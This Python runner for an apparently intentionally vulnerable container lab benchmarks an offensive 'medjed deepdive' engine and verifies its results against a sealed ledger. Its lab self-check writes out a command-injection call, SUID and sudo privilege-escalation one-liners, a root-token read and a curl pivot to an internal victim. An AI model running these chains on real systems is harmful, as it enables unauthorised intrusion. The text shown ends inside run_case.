#!/usr/bin/env python3
"""Benchmark runner for the medjed deep-dive range lab.

Commands:

    python3 benchmark/run.py list [--json]
    python3 benchmark/run.py up --case ID
    python3 benchmark/run.py down --case ID
    python3 benchmark/run.py run --case ID [--json]
    python3 benchmark/run.py run --all [--json]

The lab is deliberately vulnerable and disposable. This runner is the only
place that touches the host-side isolation guard: rootful Podman with netavark
gives the host a route to the "internal" inner network, so `up` installs a
scoped nftables output drop for 172.31.1.0/24 and `down` removes it. Container
to container traffic is forwarded, not output, so the pivot still works.

Backend: rootful Podman via passwordless sudo. Rootless Podman (the plain
`docker` wrapper on this host) has no host route to bridge IPs, so the
benchmark cannot reach the foothold at 172.31.0.10 from the host.
"""

import argparse
import fcntl
import hashlib
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from contextlib import contextmanager
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
BENCH = ROOT / "benchmark"
CASES_FILE = BENCH / "cases.json"
ROE = BENCH / "roe.lab.json"
RESULTS = BENCH / "results"
RUN = BENCH / "run"
STATE_FILE = RUN / "lab.json"
MEDJED = ROOT / "bin" / "medjed"
INSTRUMENTS = os.environ.get("MEDJED_BENCH_INSTRUMENTS")

BASE_IMAGE = "localhost/kali-recon:latest"
LAB_IMAGE = "medjed-deepdive-lab:latest"
GUARD_TABLE = "medjed_lab"
INNER_CIDR = "172.31.1.0/24"
FOOTHOLD_HEALTH = "http://172.31.0.10:8080/health"
FOOTHOLD_ROOT = "http://172.31.0.10:8080/"
VICTIM_HEALTH = "http://172.31.1.20:4444/health"

EXPECTED_NODES = ["map", "foothold", "privesc", "pivot", "lateral", "report"]

QUIET_STDOUT = False


class LabError(Exception):
    pass


def log(message):
    print(message, file=sys.stderr if QUIET_STDOUT else sys.stdout, flush=True)


@contextmanager
def run_lock():
    """One case at a time: the subnets, state and ledger are fixed paths.

    Without this, a second `run.py` deletes/recreates the first run's state
    directory and both engines append to the same ledger, so the first seal
    cannot verify. Fail closed instead of producing a contaminated episode.
    """
    RUN.mkdir(parents=True, exist_ok=True)
    lock_path = RUN / "lab.lock"
    handle = open(lock_path, "w", encoding="utf-8")
    try:
        try:
            fcntl.flock(handle, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except BlockingIOError as exc:
            raise LabError(
                f"another benchmark run is active ({lock_path} is held); "
                "wait for it to finish before starting a case"
            ) from exc
        yield
    finally:
        try:
            fcntl.flock(handle, fcntl.LOCK_UN)
        finally:
            handle.close()


# ---------------------------------------------------------------------------
# process helpers


def run_cmd(args, timeout=120):
    args = [str(arg) for arg in args]
    try:
        return subprocess.run(args, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired as exc:
        raise LabError(f"command timed out after {timeout}s: {' '.join(args)}") from exc
    except FileNotFoundError as exc:
        raise LabError(f"command not found: {args[0]}") from exc


def sudo(args, timeout=120):
    return run_cmd(["sudo", "-n"] + [str(arg) for arg in args], timeout=timeout)


def podman(args, timeout=120):
    return sudo(["podman"] + [str(arg) for arg in args], timeout=timeout)


def nft(args, timeout=60):
    return sudo(["nft"] + [str(arg) for arg in args], timeout=timeout)


def compose_provider():
    candidates = [
        Path.home() / ".docker" / "cli-plugins" / "docker-compose",
        Path("/usr/libexec/docker/cli-plugins/docker-compose"),
        Path("/usr/local/lib/docker/cli-plugins/docker-compose"),
        Path("/usr/lib/docker/cli-plugins/docker-compose"),
    ]
    for candidate in candidates:
        if candidate.is_file() and os.access(candidate, os.X_OK):
            return str(candidate)
    for name in ("docker-compose", "podman-compose"):
        found = shutil.which(name)
        if found:
            return found
    raise LabError(
        "no Compose provider found. Install the Docker Compose v2 plugin "
        "(docker-compose) or podman-compose, then retry."
    )


def compose_command(provider, compose_file, args):
    return [
        "sudo",
        "-n",
        f"PODMAN_COMPOSE_PROVIDER={provider}",
        "podman",
        "compose",
        "-f",
        str(compose_file),
    ] + [str(arg) for arg in args]


# ---------------------------------------------------------------------------
# backend and image


def ensure_backend():
    if sys.platform == "darwin":
        raise LabError(
            "the benchmark lab requires a Linux host: it uses rootful Podman, "
            "nftables and systemd, none of which this host provides. Run it on a "
            "Linux host or in a Linux VM."
        )
    if shutil.which("sudo") is None:
        raise LabError(
            "sudo is not installed. The lab needs rootful Podman because rootless "
            "Podman has no host route to 172.31.0.0/24."
        )
    probe = run_cmd(["sudo", "-n", "true"], timeout=15)
    if probe.returncode != 0:
        raise LabError(
            "passwordless sudo is required for rootful Podman. Rootless Podman "
            "has no host route to bridge IPs, so the host cannot reach the "
            f"foothold at 172.31.0.10. sudo said: {probe.stderr.strip()}"
        )
    for tool in ("podman", "nft", "systemctl"):
        if shutil.which(tool) is None:
            raise LabError(f"required tool not found on PATH: {tool}")
    return compose_provider()


def ensure_socket():
    active = sudo(["systemctl", "is-active", "podman.socket"], timeout=15)
    if active.stdout.strip() != "active":
        start = sudo(["systemctl", "start", "podman.socket"], timeout=30)
        if start.returncode != 0:
            raise LabError(
                "could not start podman.socket for the rootful API: "
                + (start.stderr or start.stdout).strip()
            )
    for _ in range(20):
        if sudo(["test", "-S", "/run/podman/podman.sock"], timeout=10).returncode == 0:
            return
        time.sleep(0.5)
    raise LabError("podman.socket did not create /run/podman/podman.sock")


def ensure_image():
    if podman(["image", "exists", BASE_IMAGE], timeout=30).returncode == 0:
        return
    rootless = run_cmd(["podman", "image", "exists", BASE_IMAGE], timeout=30)
    if rootless.returncode != 0:
        raise LabError(
            f"{BASE_IMAGE} is in neither the rootful nor the rootless store. "
            "Load the local image (do not pull); the lab is offline."
        )

    scratch = Path(tempfile.gettempdir())
    scratch.mkdir(parents=True, exist_ok=True)
    tar = scratch / "medjed-kali-recon.tar"
    if shutil.disk_usage(scratch).free < 9 * 1024**3:
        raise LabError(
            f"need about 9 GiB free in {scratch} to import the base image; "
            "free space and retry."
        )
    log(
        "base image is only in the rootless store; importing into the rootful "
        "store (one-time, ~8 GB, about 90 seconds)"
    )
    tar.unlink(missing_ok=True)
    save = run_cmd(
        ["podman", "save", "--format", "docker-archive", "-o", str(tar), BASE_IMAGE],
        timeout=1800,
    )
    if save.returncode != 0:
        tar.unlink(missing_ok=True)
        raise LabError("podman save failed: " + (save.stderr or save.stdout).strip())
    try:
        load = podman(["load", "-i", str(tar)], timeout=1800)
        if load.returncode != 0:
            raise LabError("podman load failed: " + (load.stderr or load.stdout).strip())
    finally:
        tar.unlink(missing_ok=True)
    if podman(["image", "exists", BASE_IMAGE], timeout=30).returncode != 0:
        raise LabError("base image import finished but the rootful store still lacks it")


# ---------------------------------------------------------------------------
# host isolation guard


def guard_present():
    result = nft(["list", "table", "inet", GUARD_TABLE], timeout=30)
    if result.returncode != 0:
        detail = result.stderr + result.stdout
        if "No such file" in detail or "does not exist" in detail:
            return False
        raise LabError("could not inspect the nft guard: " + detail.strip())
    text = result.stdout
    if f"ip daddr {INNER_CIDR} drop" not in text or "hook output" not in text:
        raise LabError(
            f"nft table inet {GUARD_TABLE} exists but is not the lab guard; "
            "refusing to touch it. Remove it yourself or choose another host."
        )
    return True


def ensure_guard():
    if guard_present():
        return False
    table = nft(["add", "table", "inet", GUARD_TABLE])
    if table.returncode != 0:
        raise LabError("could not create the nft guard table: " + (table.stderr or table.stdout).strip())
    chain = nft(
        [
            "add",
            "chain",
            "inet",
            GUARD_TABLE,
            "output",
            "{ type filter hook output priority -10; policy accept; }",
        ]
    )
    if chain.returncode != 0:
        nft(["delete", "table", "inet", GUARD_TABLE])
        raise LabError("could not create the nft guard chain: " + (chain.stderr or chain.stdout).strip())
    rule = nft(["add", "rule", "inet", GUARD_TABLE, "output", "ip", "daddr", INNER_CIDR, "drop"])
    if rule.returncode != 0:
        nft(["delete", "table", "inet", GUARD_TABLE])
        raise LabError("could not add the nft guard rule: " + (rule.stderr or rule.stdout).strip())
    if not guard_present():
        raise LabError("nft guard was created but is not visible")
    return True


def remove_guard():
    if not guard_present():
        return False
    result = nft(["delete", "table", "inet", GUARD_TABLE])
    if result.returncode != 0:
        raise LabError("could not remove the nft guard: " + (result.stderr or result.stdout).strip())
    return True


# ---------------------------------------------------------------------------
# HTTP helpers


def http_get(url, timeout):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as response:
            body = response.read(1 << 20).decode("utf-8", "replace")
            return response.status, dict(response.headers), body
    except urllib.error.HTTPError as exc:
        body = exc.read(1 << 20).decode("utf-8", "replace")
        return exc.code, dict(exc.headers), body


def host_can_reach(url, timeout):
    try:
        status, _, _ = http_get(url, timeout)
        return True, f"HTTP {status}"
    except (urllib.error.URLError, TimeoutError, ConnectionError, OSError) as exc:
        return False, str(exc)


def exec_foothold(command, timeout=15):
    url = FOOTHOLD_ROOT + "exec?" + urllib.parse.urlencode({"cmd": command})
    status, _, body = http_get(url, timeout)
    if status != 200:
        raise LabError(f"foothold /exec returned HTTP {status}: {body[:200]}")
    return body


def wait_health(timeout=120):
    deadline = time.monotonic() + timeout
    last = "no attempt"
    while time.monotonic() < deadline:
        try:
            status, _, body = http_get(FOOTHOLD_HEALTH, timeout=3)
            if status == 200 and body.strip() == "ok":
                return
            last = f"HTTP {status}: {body.strip()[:80]}"
        except (urllib.error.URLError, TimeoutError, ConnectionError, OSError) as exc:
            last = str(exc)
        time.sleep(1)
    raise LabError(f"foothold health did not become ok within {timeout}s ({last})")


def pivot_command(token, command):
    payload = json.dumps({"token": token, "cmd": command})
    return (
        "curl -sS -X POST --data-binary "
        + shlex.quote(payload)
        + " http://172.31.1.20:4444/exec"
    )


VECTOR_CHECKS = {
    # (root proof, marker, token read through the same privesc vector)
    "suid-find": (
        "find /tmp -maxdepth 0 -exec id \\;",
        "euid=0(root)",
        "find /tmp/token-victim -maxdepth 0 -exec cat {} \\;",
    ),
    "suid-bash": (
        "/usr/local/bin/bash -p -c id",
        "uid=0(root)",
        "/usr/local/bin/bash -p -c 'cat /tmp/token-victim'",
    ),
    "sudo-find": (
        "sudo -n /usr/bin/find /tmp -maxdepth 0 -exec id \\;",
        "uid=0(root)",
        "sudo -n /usr/bin/find /tmp/token-victim -maxdepth 0 -exec cat {} \\;",
    ),
}


def check_lab(case):
    status, headers, body = http_get(FOOTHOLD_HEALTH, timeout=3)
    if status != 200 or body.strip() != "ok":
        raise LabError(f"foothold health is not ok: HTTP {status} {body[:120]!r}")

    status, headers, body = http_get(FOOTHOLD_ROOT, timeout=3)
    if status != 200 or headers.get("X-Lab") != "cmdi":
        raise LabError(
            "foothold / did not return X-Lab: cmdi "
            f"(HTTP {status}, header {headers.get('X-Lab')!r})"
        )

    identity = exec_foothold("id")
    if "uid=65534(nobody)" not in identity:
        raise LabError(f"foothold /exec did not drop to nobody: {identity[:200]!r}")

    check = VECTOR_CHECKS.get(case["vector"])
    if check is None:
        raise LabError(f"no lab self-check for vector {case['vector']!r}")
    vector_command, vector_marker, token_command = check
    privesc = exec_foothold(vector_command).strip()
    if vector_marker not in privesc:
        raise LabError(
            f"vector {case['vector']} did not yield root: {privesc[:200]!r} "
            f"(wanted {vector_marker!r})"
        )
    # The token is root-only (0600). Read it through the case's privesc vector
    # so the lab self-check proves the same prerequisite as the chain.
    token = exec_foothold(token_command).strip()
    if token != "victim-token":
        raise LabError(f"foothold token file is not readable through the vector: {token!r}")

    pivot_health = exec_foothold(f"curl -sS --max-time 3 {VICTIM_HEALTH}").strip()
    if pivot_health != "ok":
        raise LabError(f"foothold cannot reach the victim: {pivot_health[:200]!r}")

    reachable, detail = host_can_reach(VICTIM_HEALTH, timeout=3)
    if reachable:
        raise LabError(
            f"host can reach the inner victim ({detail}); the nft guard is not "
            "effective. Do not run the benchmark with this topology."
        )

    pivot_identity = exec_foothold(pivot_command("victim-token", "id")).strip()
    if "uid=65534(nobody)" not in pivot_identity:
        raise LabError(f"victim /exec did not drop to nobody: {pivot_identity[:200]!r}")

    flag = None
    if case["vector"] == "suid-find":
        flag = exec_foothold(
            pivot_command("victim-token", "find /root/flag.txt -exec cat {} \\;")
        ).strip()
        if "MEDJED{deep-dive-lateral}" not in flag:
            raise LabError(f"victim flag was not readable through the pivot: {flag[:200]!r}")

    return {
        "identity": identity.strip(),
        "token": token,
        "privesc": privesc,
        "pivot_identity": pivot_identity.strip(),
        "flag": flag,
        "host_blocked": detail,
    }


# ---------------------------------------------------------------------------
# case state


def load_cases():
    if not CASES_FILE.is_file():
        raise LabError("benchmark/cases.json is missing; run: python3 benchmark/generate.py")
    data = json.loads(CASES_FILE.read_text(encoding="utf-8"))
    if not isinstance(data, list):
        raise LabError("benchmark/cases.json must contain a list")
    return data


def case_by_id(cases, case_id):
    for case in cases:
        if case.get("id") == case_id:
            return case
    known = ", ".join(case.get("id", "?") for case in cases)
    raise LabError(f"unknown case {case_id!r}; known cases: {known}")


def load_state():
    try:
        data = json.loads(STATE_FILE.read_text(encoding="utf-8"))
    except (FileNotFoundError, json.JSONDecodeError):
        return {}
    return data if isinstance(data, dict) else {}


def save_state(state):
    STATE_FILE.parent.mkdir(parents=True, exist_ok=True)
    STATE_FILE.write_text(json.dumps(state, indent=2) + "\n", encoding="utf-8")


def case_compose(case_id, case=None):
    if case is not None:
        return BENCH / case["compose"]
    return BENCH / "cases" / case_id / "compose.yaml"


# ---------------------------------------------------------------------------
# up / down


def up(case):
    provider = ensure_backend()
    ensure_socket()
    ensure_image()

    state = load_state()
    if state.get("case") and state["case"] != case["id"]:
        log(f"stopping case {state['case']} first (the lab subnets are fixed)")
        down(state["case"])

    compose_file = case_compose(case["id"], case)
    if not compose_file.is_file():
        raise LabError(f"missing compose file {compose_file}; run: python3 benchmark/generate.py")

    log(f"starting case {case['id']} (vector {case['vector']})")
    result = run_cmd(
        compose_command(provider, compose_file, ["up", "-d", "--build"]),
        timeout=900,
    )
    if result.returncode != 0:
        if result.stdout:
            log("compose stdout:\n" + result.stdout[-6000:])
        if result.stderr:
            log("compose stderr:\n" + result.stderr[-6000:])
        raise LabError(f"compose up failed for case {case['id']}")

    ensure_guard()
    try:
        wait_health(120)
        observed = check_lab(case)
    except LabError:
        logs = run_cmd(
            compose_command(provider, compose_file, ["logs", "--no-color", "--tail", "50"]),
            timeout=60,
        )
        if logs.stdout:
            log("compose logs (tail):\n" + logs.stdout[-6000:])
        raise

    save_state(
        {
            "case": case["id"],
            "vector": case["vector"],
            "compose": str(compose_file.relative_to(ROOT)),
            "provider": provider,
            "started_at": datetime.now(timezone.utc).isoformat(),
        }
    )

    log(f"case {case['id']} is up (vector {case['vector']})")
    log(f"  foothold  172.31.0.10:8080  health=ok  /exec -> {observed['identity']}")
    log(f"  privesc   {case['vector']} -> {observed['privesc']}")
    log("  victim    172.31.1.20:4444  health=ok through the foothold; host curl blocked")
    log(f"  token     /tmp/token-victim -> {observed['token']}")
    log(f"  pivot     victim /exec -> {observed['pivot_identity']}")
    if observed["flag"] is not None:
        log(f"  flag      {observed['flag']}")
    else:
        log("  flag      not read by this vector's self-check (privesc-only case)")
    log(f"  guard     nft inet {GUARD_TABLE}: drop host output to {INNER_CIDR}")
    return observed


def down(case_id):
    provider = ensure_backend()
    cases = load_cases() if CASES_FILE.is_file() else []
    case = next((item for item in cases if item.get("id") == case_id), None)
    compose_file = case_compose(case_id, case)

    if compose_file.is_file():
        result = run_cmd(
            compose_command(provider, compose_file, ["down", "-v", "--remove-orphans"]),
            timeout=180,
        )
        if result.returncode != 0:
            log(
                f"compose down for {case_id} returned {result.returncode}; "
                "continuing with network and guard cleanup"
            )
            if result.stderr:
                log(result.stderr[-2000:])
    else:
        log(f"no compose file for {case_id}; cleaning up by name")

    listing = podman(["network", "ls", "--format", "{{.Name}}"], timeout=30)
    existing = set(listing.stdout.split())
    for name in (f"{case_id}_edge", f"{case_id}_inner"):
        if name in existing:
            removed = podman(["network", "rm", "-f", name], timeout=60)
            if removed.returncode != 0:
                log(f"could not remove network {name}: {(removed.stderr or removed.stdout).strip()}")

    remove_guard()
    state = load_state()
    if state.get("case") == case_id:
        STATE_FILE.unlink(missing_ok=True)
    log(f"case {case_id} is down; containers, networks, and the host guard are removed")
    return 0


# ---------------------------------------------------------------------------
# engine and results


def engine_available():
    if not MEDJED.is_file():
        return False, f"missing {MEDJED}"
    try:
        result = run_cmd([str(MEDJED), "deepdive", "nodes", "--json"], timeout=20)
    except LabError as exc:
        return False, str(exc)
    if result.returncode != 0:
        detail = (result.stderr or result.stdout).strip().splitlines()
        return False, detail[-1] if detail else f"exit {result.returncode}"
    try:
        data = json.loads(result.stdout)
    except json.JSONDecodeError as exc:
        return False, f"deepdive nodes did not return JSON: {exc}"
    text = json.dumps(data)
    missing = [name for name in EXPECTED_NODES if name not in text]
    if missing:
        return False, f"deepdive nodes is missing {missing}"
    return True, ""


def parse_engine_json(stdout):
    text = stdout.strip()
    if not text:
        raise LabError("deepdive run produced no JSON on stdout")
    try:
        return json.loads(text)
    except json.JSONDecodeError:
        pass

    lines = text.splitlines()
    for start in range(len(lines)):
        for end in range(len(lines), start, -1):
            candidate = "\n".join(lines[start:end]).strip()
            if candidate.startswith("{") and candidate.endswith("}"):
                try:
                    return json.loads(candidate)
                except json.JSONDecodeError:
                    continue
    first, last = text.find("{"), text.rfind("}")
    if first != -1 and last > first:
        try:
            return json.loads(text[first : last + 1])
        except json.JSONDecodeError:
            pass
    raise LabError("could not parse deepdive JSON from stdout: " + text[:400])


def _explicit_reached(value):
    """Return True only for an explicit boolean node verdict.

    The engine may report a node as a bare boolean or as an object with a
    ``reached``/``ok``/``confirmed`` field. A string, a missing field, a
    names-only list entry, or any other truthy value is not proof.
    """
    if isinstance(value, dict):
        for key in ("reached", "ok", "confirmed"):
            if key in value:
                return value[key] is True
        return False
    return value is True


def normalize_nodes(data):
    """Normalize the engine's node payload without trusting truthiness.

    A fabricated payload that only names nodes, or that writes ``"false"``,
    must score zero. Scoring itself uses the ledger/evidence cross-check; this
    parser is the strict shape check for the engine's own claim.
    """
    raw = data.get("nodes")
    if raw is None:
        raw = data.get("node_map")
    if raw is None and isinstance(data.get("result"), dict):
        raw = data["result"].get("nodes")

    nodes = {name: False for name in EXPECTED_NODES}
    if isinstance(raw, dict):
        for name in EXPECTED_NODES:
            nodes[name] = _explicit_reached(raw.get(name, False))
    elif isinstance(raw, list):
        for item in raw:
            if not isinstance(item, dict):
                continue
            name = item.get("name") or item.get("node") or item.get("id")
            if name in nodes:
                nodes[name] = _explicit_reached(item)
    return nodes


def cross_check_nodes(claimed, derived):
    """A node needs both the engine's explicit claim and verified evidence."""
    return {
        name: bool(claimed.get(name) is True and derived.get(name) is True)
        for name in EXPECTED_NODES
    }


def extract_stop_reason(data):
    for key in ("stop_reason", "stop", "reason"):
        value = data.get(key)
        if isinstance(value, str) and value:
            return value
    return "unknown"


def extract_actions(data, ledger_file):
    value = data.get("actions")
    if isinstance(value, int):
        return value
    if isinstance(value, list):
        return len(value)
    if isinstance(value, dict):
        for key in ("total", "used", "count"):
            if isinstance(value.get(key), int):
                return value[key]
    for key in ("action_count", "actions_used"):
        if isinstance(data.get(key), int):
            return data[key]
    budget = data.get("budget")
    if isinstance(budget, dict) and isinstance(budget.get("used"), int):
        return budget["used"]

    if ledger_file and ledger_file.is_file():
        actions = 0
        decisions = 0
        for line in ledger_file.read_text(encoding="utf-8", errors="replace").splitlines():
            try:
                record = json.loads(line)
            except json.JSONDecodeError:
                continue
            if record.get("phase") == "action" or record.get("type") == "action":
                actions += 1
            if record.get("phase") == "decision":
                decisions += 1
        return actions or decisions
    return 0


DIGEST_RE = re.compile(r"^[0-9a-f]{64}$")


def _ledger_accept(path, state_dir, engagement, not_before):
    """Accept a ledger only inside state_dir, from this engagement, and fresh."""
    try:
        resolved = Path(path).resolve()
        root = Path(state_dir).resolve()
    except OSError:
        return None
    if resolved != root and root not in resolved.parents:
        return None
    file = resolve_ledger_file(resolved)
    if file is None:
        return None
    file = file.resolve()
    if root not in file.parents:
        return None
    try:
        modified = file.stat().st_mtime
    except OSError:
        return None
    if not_before is not None and modified < not_before - 5:
        return None
    if not engagement:
        return None
    try:
        lines = file.read_text(encoding="utf-8", errors="replace").splitlines()
    except OSError:
        return None
    records = 0
    for line in lines:
        if not line.strip():
            continue
        try:
            record = json.loads(line)
        except json.JSONDecodeError:
            return None
        if not isinstance(record, dict) or record.get("engagement") != engagement:
            return None
        records += 1
    if records == 0:
        return None
    return resolved


def resolve_ledger(data, state_dir, not_before=None):
    """Return a verified ledger path under state_dir.

    The engine names its ledger, but the runner must not follow it outside the
    per-case state directory. Every accepted candidate (explicit or fallback)
    must belong to the run's engagement and be newer than ``not_before``.
    """
    state_dir = Path(state_dir)
    engagement = data.get("engagement") if isinstance(data, dict) else None
    if not isinstance(engagement, str):
        engagement = ""

    candidates = []
    for key in ("ledger", "ledger_path", "ledger_dir"):
        value = data.get(key) if isinstance(data, dict) else None
        if isinstance(value, str):
            candidates.append(value)
    if isinstance(data, dict) and isinstance(data.get("result"), dict):
        for key in ("ledger", "ledger_path"):
            value = data["result"].get(key)
            if isinstance(value, str):
                candidates.append(value)

    for value in candidates:
        path = Path(value)
        if not path.is_absolute():
            path = state_dir / path
        accepted = _ledger_accept(path, state_dir, engagement, not_before)
        if accepted is not None:
            return accepted

    files = sorted(
        state_dir.rglob("*.jsonl"),
        key=lambda item: item.stat().st_mtime,
        reverse=True,
    )
    for preferred in (f"{state_dir.name}.jsonl", "ledger.jsonl"):
        for item in files:
            if item.name == preferred:
                accepted = _ledger_accept(item, state_dir, engagement, not_before)
                if accepted is not None:
                    return accepted
    for item in files:
        accepted = _ledger_accept(item, state_dir, engagement, not_before)
        if accepted is not None:
            return accepted
    return None


def resolve_ledger_file(path):
    if path is None:
        return None
    if path.is_file():
        return path
    if path.is_dir():
        files = sorted(
            path.glob("*.jsonl"),
            key=lambda item: item.stat().st_mtime,
            reverse=True,
        )
        if files:
            for preferred in (f"{path.name}.jsonl", "ledger.jsonl"):
                for item in files:
                    if item.name == preferred:
                        return item
            return files[0]
    return None


def load_engine_report(state_dir):
    """Read the engine report and its raw bytes, or return (None, b"")."""
    state = Path(state_dir).resolve()
    path = (state / "report.json").resolve()
    if state not in path.parents:
        return None, b""
    try:
        raw = path.read_bytes()
    except OSError:
        return None, b""
    try:
        data = json.loads(raw)
    except json.JSONDecodeError:
        return None, raw
    if not isinstance(data, dict) or data.get("schema") != 1:
        return None, raw
    return data, raw


def ledger_results(ledger_file):
    """Index executed ledger results by action id."""
    results = {}
    if ledger_file is None:
        return results
    file = resolve_ledger_file(Path(ledger_file))
    if file is None:
        return results
    try:
        lines = file.read_text(encoding="utf-8", errors="replace").splitlines()
    except OSError:
        return results
    for line in lines:
        if not line.strip():
            continue
        try:
            record = json.loads(line)
        except json.JSONDecodeError:
            continue
        if not isinstance(record, dict):
            continue
        if record.get("phase") != "result" or record.get("outcome") != "executed":
            continue
        action_id = record.get("action_id")
        if isinstance(action_id, str) and action_id:
            results[action_id] = record
    return results


def evidence_root(state_dir):
    """Resolve the case evidence directory and keep it under the state dir."""
    state = Path(state_dir).resolve()
    evidence = (state / "evidence").resolve()
    if state not in evidence.parents:
        return None
    return evidence


def evidence_digest(state_dir, digest):
    """Resolve a stdout digest to a content-addressed evidence file.

    The file must live under ``<state_dir>/evidence`` and its bytes must hash
    back to the digest. A ledger record alone is not evidence.
    """
    if not isinstance(digest, str) or not DIGEST_RE.match(digest):
        return None
    evidence = evidence_root(state_dir)
    if evidence is None:
        return None
    path = (evidence / digest[:2] / digest).resolve()
    if evidence not in path.parents:
        return None
    if not path.is_file():
        return None
    try:
        actual = hashlib.sha256(path.read_bytes()).hexdigest()
    except OSError:
        return None
    if actual != digest:
        return None
    return digest


def derive_nodes(state_dir, ledger_file, ledger_ok, engagement="", expected=None):
    """Derive node truth from the engine report plus verified ledger evidence.

    Engine stdout alone is not proof. Each node needs an oracle-confirmed step
    in the report, an executed result record for that step's action id, and a
    content-addressed evidence blob under the case evidence directory. The
    report node needs the written report artifact and a verified ledger.
    """
    names = list(expected or EXPECTED_NODES)
    nodes = {name: False for name in EXPECTED_NODES}
    evidence = {name: [] for name in EXPECTED_NODES}
    if not ledger_ok or ledger_file is None:
        return nodes, evidence
    report, report_bytes = load_engine_report(state_dir)
    if report is None:
        return nodes, evidence
    if engagement and report.get("engagement") != engagement:
        return nodes, evidence

    records = ledger_results(ledger_file)
    steps = report.get("steps")
    if not isinstance(steps, list):
        steps = []
    for step in steps:
        if not isinstance(step, dict):
            continue
        name = step.get("node")
        if name not in names or step.get("oracle_ok") is not True:
            continue
        record = records.get(step.get("action_id"))
        if record is None:
            continue
        digest = evidence_digest(state_dir, record.get("stdout_digest"))
        if digest is None:
            continue
        nodes[name] = True
        if digest not in evidence[name]:
            evidence[name].append(digest)

    reported = report.get("nodes")
    if isinstance(reported, dict) and reported.get("report") is True:
        nodes["report"] = True
        evidence["report"] = [hashlib.sha256(report_bytes).hexdigest()]
    return nodes, evidence


def verify_flag(state_dir, ledger_file, observed_flag, ledger_ok=True):
    """Require the flag-pivot evidence blob and its ledger host.

    The lab flag is a fixed fixture (see benchmark/README.md), so this is the
    strongest offline check available: the flag must come from the flag-pivot
    template, the ledger record must name the foothold host, and the evidence
    blob must contain the observed value.
    """
    if not ledger_ok or not observed_flag or ledger_file is None:
        return None
    report, _ = load_engine_report(state_dir)
    if report is None:
        return None
    records = ledger_results(ledger_file)
    steps = report.get("steps")
    if not isinstance(steps, list):
        return None
    for step in steps:
        if not isinstance(step, dict):
            continue
        if step.get("template") != "DD-LAT-FLAG-PIVOT-001" or step.get("oracle_ok") is not True:
            continue
        record = records.get(step.get("action_id"))
        if record is None:
            continue
        digest = evidence_digest(state_dir, record.get("stdout_digest"))
        if digest is None:
            continue
        target = step.get("target")
        host = target.get("host") if isinstance(target, dict) else None
        if record.get("host") != host or host != "172.31.0.10":
            continue
        evidence = evidence_root(state_dir)
        if evidence is None:
            continue
        blob = evidence / digest[:2] / digest
        try:
            text = blob.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        if observed_flag in text:
            return digest
    return None


def ledger_verify(ledger_file):
    result = run_cmd(
        [str(MEDJED), "ledger", "verify", "--ledger", str(ledger_file)],
        timeout=120,
    )
    return result.returncode == 0, (result.stdout + result.stderr).strip()


def seal_ledger(ledger_path, ledger_file, seal_path):
    seal_path.parent.mkdir(parents=True, exist_ok=True)

    # The benchmark contract asks for `seal --ledger <dir> --out <file>`.
    first = run_cmd(
        [str(MEDJED), "seal", "--ledger", str(ledger_path), "--out", str(seal_path)],
        timeout=120,
    )
    if first.returncode == 0 and seal_path.exists():
        return True, "dir", (first.stdout + first.stderr).strip()

    # Older kernels require the ledger file and the RoE. Try that shape next.
    seal_path.unlink(missing_ok=True)
    second = run_cmd(
        [
            str(MEDJED),
            "seal",
            "--ledger",
            str(ledger_file),
            "--roe",
            str(ROE),
            "--out",
            str(seal_path),
        ],
        timeout=120,
    )
    if second.returncode == 0 and seal_path.exists():
        return True, "file+roe", (second.stdout + second.stderr).strip()
    return (
        False,
        "none",
        "dir form: "
        + (first.stderr or first.stdout).strip()
        + " | file form: "
        + (second.stderr or second.stdout).strip(),
    )


def seal_verify(seal_path, ledger_file):
    result = run_cmd(
        [
            str(MEDJED),
            "seal",
            "verify",
            "--seal",
            str(seal_path),
            "--ledger",
            str(ledger_file),
        ],
        timeout=120,
    )
    return result.returncode == 0, (result.stdout + result.stderr).strip()


def compute_reward(nodes, expected):
    """Fraction of expected nodes reached. No report bonus."""
    if not expected:
        return 0.0
    earned = sum(1.0 for name in expected if nodes.get(name) is True)
    return round(earned / float(len(expected)), 4)


def rel(path):
    if path is None:
        return None
    try:
        return str(Path(path).resolve().relative_to(ROOT))
    except ValueError:
        return str(path)


def explain_failed_steps(state_dir, limit=5):
    """Surface the engine's own failed-oracle steps when a node is missing."""
    report = state_dir / "report.json"
    if not report.is_file():
        return
    try:
        data = json.loads(report.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return
    steps = data.get("steps")
    if not isinstance(steps, list):
        return
    failed = [
        step
        for step in steps
        if isinstance(step, dict) and step.get("oracle_ok") is False
    ]
    if not failed:
        return
    log("  engine steps with a failed oracle (last %d):" % min(limit, len(failed)))
    for step in failed[-limit:]:
        log(
            "    template=%s instrument=%s target=%s"
            % (step.get("template"), step.get("instrument"), step.get("target"))
        )


def run_case(case):
    observed = up(case)

    available, reason = engine_available()
    if not available:
        log("ENGINE NOT READY: bin/medjed deepdive is not available in this build.")
        log(f"  reason: {reason}")
        log(
            f"  lab is up for case {case['id']}; skipped: deepdive run, ledger "
            f"verify, seal, and results/{case['id']}.json"
        )
        return {"case": case["id"], "engine_ready": False, "reason": reason}, 2

    state_dir = RUN / case["id"]
    # A benchmark run starts from a clean topology. Reusing a previous state
    # would skip every pair the earlier attempt executed and score a stale
    # report, which is exactly how a regression hides.
    if state_dir.exists():
        shutil.rmtree(state_dir)
    state_dir.mkdir(parents=True, exist_ok=True)
    ledger_dir = state_dir / "ledger"
    evidence_dir = state_dir / "evidence"
    command = [
        str(MEDJED),
        "deepdive",
        "run",
        "--target",
        case["target"],
        "--roe",
        str(ROE),
        "--state",
        str(state_dir),
        "--ledger",
        str(ledger_dir),
        "--evidence",
        str(evidence_dir),
    ]
    if INSTRUMENTS:
        command.extend(["--instruments", INSTRUMENTS])
    command.append("--json")
    log("running: " + " ".join(shlex.quote(part) for part in command))
    started_wall = time.time()
    started = time.monotonic()
    result = run_cmd(command, timeout=1800)
    elapsed = time.monotonic() - started
    if result.returncode != 0:
        if result.stdout:
            log("engine stdout:\n" + result.stdout[-6000:])
        if result.stderr:
            log("engine stderr:\n" + result.stderr[-6000:])
        raise LabError(f"deepdive run failed for {case['id']} (exit {result.returncode})")

